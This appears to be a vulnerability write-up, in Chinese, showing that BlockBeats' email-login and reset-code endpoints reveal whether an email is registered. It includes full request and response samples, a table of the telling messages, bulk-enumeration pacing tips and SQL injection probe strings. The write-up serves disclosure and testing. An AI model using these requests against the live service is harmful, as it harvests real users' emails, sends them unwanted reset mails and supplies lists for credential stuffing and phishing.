# BlockBeats appapi 邮箱账号枚举 oracle

## 结论
`appapi.theblockbeats.info` 的 `/v2/user/email-login` 与 `/v2/user/email-code`
对「邮箱是否已注册」返回不同固定文案，零凭据即可匿名枚举平台注册用户邮箱；
无图形验证码、无频率限制。严重度 low（信息泄露/可做后续撞库与定向钓鱼的名单来源）。

## 请求样本

### A. 登录口（positive 分支）
```
POST /v2/user/email-login HTTP/1.1
Host: appapi.theblockbeats.info
Content-Type: application/json

{"email":"<已注册邮箱>","password":"<任意口令>"}
```
```
HTTP/1.1 200
{"status":1,"message":"密码错误"}
```

### B. 登录口（negative 分支）
```
POST /v2/user/email-login HTTP/1.1
Host: appapi.theblockbeats.info
Content-Type: application/json

{"email":"no_such_<rand>@mailinator.com","password":"<任意口令>"}
```
```
HTTP/1.1 200
{"status":1,"message":"账号不存在"}
```

### C. 发码口（第二条独立信道）
```
POST /v2/user/email-code HTTP/1.1
Host: appapi.theblockbeats.info
Content-Type: application/json

{"email":"no_such_<rand>@mailinator.com"}
```
```
HTTP/1.1 200
{"status":1,"message":"邮箱不存在，请输入正确邮箱地址！"}
```
已注册邮箱走该分支会返回「重置密码邮箱发送成功」并真实发信。

## 判据表
| 接口 | 存在 | 不存在 |
|---|---|---|
| /v2/user/email-login | {"status":1,"message":"密码错误"} | {"status":1,"message":"账号不存在"} |
| /v2/user/email-code  | {"status":1,"message":"重置密码邮箱发送成功"} | {"status":1,"message":"邮箱不存在，请输入正确邮箱地址！"} |

HTTP 状态码两侧都是 200，只能看 message。

## 交叉验证（同库的 Web 端）
```
POST https://api.blockbeats.cn/v2/user/login   {"email":"<同一邮箱>","password":"<任意口令>"}
  → {"message":"密码无效"}                # 存在
POST https://api.blockbeats.cn/v2/user/emailPwd {"email":"<同一邮箱>"}
  → {"message":"重置密码邮箱发送成功"}     # 存在
```

## 复现注意
- 全程 `curl --noproxy '*'`（或 requests `trust_env=False`）直连源站，
  代理会返回代理页导致全阴性。
- 先跑 negative 基线，再跑 positive，最后批量；单线程 2–5s 间隔。
- positive 样本建议用站点公开邮箱或自己刚注册的账号，避免对真实用户反复触发发信。
- 已排除 SQL 注入：`' OR '1'='1`、`x' AND SLEEP(3)--` 时间平坦、文案不变。

## 失败/证伪
- 新注册邮箱在该接口若也回「账号不存在」→ oracle 不成立。
  实测：编造邮箱注册后立刻由「账号不存在」变为「密码错误」，故成立。